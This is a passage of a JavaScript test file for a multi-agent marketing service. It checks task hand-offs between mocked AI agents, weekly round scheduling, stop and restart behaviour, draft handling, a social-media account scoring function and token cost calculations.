  assert.ok(t.tasks.every((x) => x.state === 'done'), JSON.stringify(t.tasks.map((x) => [x.who, x.state]))); assert.equal(t.tasks.length, 7); assert.equal(t.tasks[6].who, 'ping'); assert.equal(t.tasks[6].from, 'writer');
  assert.deepEqual(seen().sort(), ['Cite', 'Knot', 'Ping', 'Ping', 'Radar', 'Spark', 'Writer'], 'each job once'); const first = (w, n = 0) => ai.claude.filter((b) => b.messages.length === 1 && who(b) === w)[n];
  assert.match(first('Cite').messages[0].content, /Writer is finished/); assert.match(first('Cite').messages[0].content, /https:\/\/site\.example\/page/); assert.ok(!first('Cite').messages[0].content.includes('secret'), 'nothing private travels in an address');
  assert.match(first('Ping', 1).messages[0].content, /handed to you by Writer/); assert.ok(!first('Radar').tools.some((x) => ['my_mail', 'my_saved'].includes(x.name))); assert.match(first('Radar').system, /Never call it an ERP/);
  const desk = (await call('GET', '/api/squad/shikshasync/desk')).body.drafts; assert.equal(desk.length, 1); assert.equal(desk[0].who, 'writer'); assert.ok(desk[0].text.length > 9000, 'a whole article fits');
  assert.equal((await call('POST', `/api/work/${desk[0].run}/drafts/${desk[0].id}`, { act: 'copy', text: desk[0].text })).body.draft.text.length, desk[0].text.length); assert.equal((await call('GET', '/api/squad/shikshasync/desk')).body.drafts.length, 0); assert.equal(net.app.filter((x) => x.body.title === 'Article one').length, 0);
});
test('marketing: the next round uses what you report, and a task never starts twice', async () => {
  ai.claude = []; assert.equal((await call('POST', '/api/squad/shikshasync/next', { news: 'Two schools called' })).status, 200); const { squadNext } = await import('../squad.mjs'); const { makeD1Repo } = await import('../d1.mjs'); const repo = makeD1Repo(db);
  await Promise.all([1, 2, 3].map(() => squadNext({ repo, cfg: { geminiKey: 'g' }, profileFor: async () => 'x', startWork: async () => {} }, 1, 'shikshasync')));
  assert.equal((await call('POST', '/api/squad/shikshasync/next', {})).status, 409, 'not while they work'); await drain(); const t = await squad(); assert.equal(t.round, 2); assert.ok(t.tasks.every((x) => x.over)); assert.match(ai.claude[0].messages[0].content, /Two schools called/);
  const n = seen(); assert.equal(new Set(t.tasks.filter((x) => x.round === 2 && !x.from).map((x) => x.run)).size, 5); assert.equal(n.filter((x) => x === 'Knot').length, 1);
});
test('marketing: stop holds for all of them, and starting again picks up what was left', async () => {
  await call('POST', '/api/squad/shikshasync/next', {}); assert.equal((await call('PUT', '/api/squad/shikshasync', { on: false })).status, 200); ai.claude = []; await drain(); let t = await squad(); assert.equal(ai.claude.length, 0, 'nobody thinks after the stop'); assert.ok(t.tasks.filter((x) => x.round === 3).every((x) => ['stopped', 'waiting'].includes(x.state)));
  assert.equal((await call('POST', '/api/squad/shikshasync/next', {})).status, 409); await call('PUT', '/api/squad/shikshasync', { on: true }); await drain(); t = await squad(); assert.ok(t.tasks.filter((x) => x.round === 3).every((x) => x.state === 'done'), JSON.stringify(t.tasks.map((x) => [x.id, x.state])));
  await db.prepare("UPDATE settings SET value = json_set(value, '$.round_at', ?) WHERE key = 'squad:shikshasync'").bind(new Date(Date.now() - 8 * 864e5).toISOString()).run();
  const at = new Date(); at.setUTCHours(6, 0, 0, 0); const jobs = []; for (let i = 0; i < 6 && (await squad()).round < 4; i++) { await worker.scheduled({ scheduledTime: +at + i * 6e4 }, env, { waitUntil: (p) => jobs.push(p) }); await Promise.all(jobs); } assert.equal((await squad()).round, 4, 'a new round every week'); await drain();
  assert.equal((await call('DELETE', '/api/squad/shikshasync')).status, 200); assert.equal((await call('GET', '/api/squad')).body.teams.length, 0); ai.by = null;
});
test('the numbers: a normal post counts, not the best one, and prices are right', () => {
  const old = (n) => new Date(Date.now() - n * 5 * 864e5).toISOString(); const j = judge({ followers: 100000, posts: [900000, 1000, 1200, 900, 1100, 1000].map((views, n) => ({ views, likes: 30, comments: 5, at: old(n + 1) })) }); assert.ok(j.views < 1200); assert.ok(j.score < 60);
  const quiet = judge({ followers: 5000, posts: [1, 2, 3, 4, 5].map((n) => ({ views: 2000, likes: 100, comments: 10, at: old(n + 20) })) }); assert.ok(quiet.flags.includes('has gone quiet')); assert.equal(judge({ followers: 10, posts: [] }).views, null);
  assert.equal(usageCost('claude-opus-5-6', { input_tokens: 1e6, output_tokens: 1e6 }), 24); assert.equal(usageCost('claude-haiku-5-5', { cache_read_input_tokens: 1e6 }), 0.01);
});
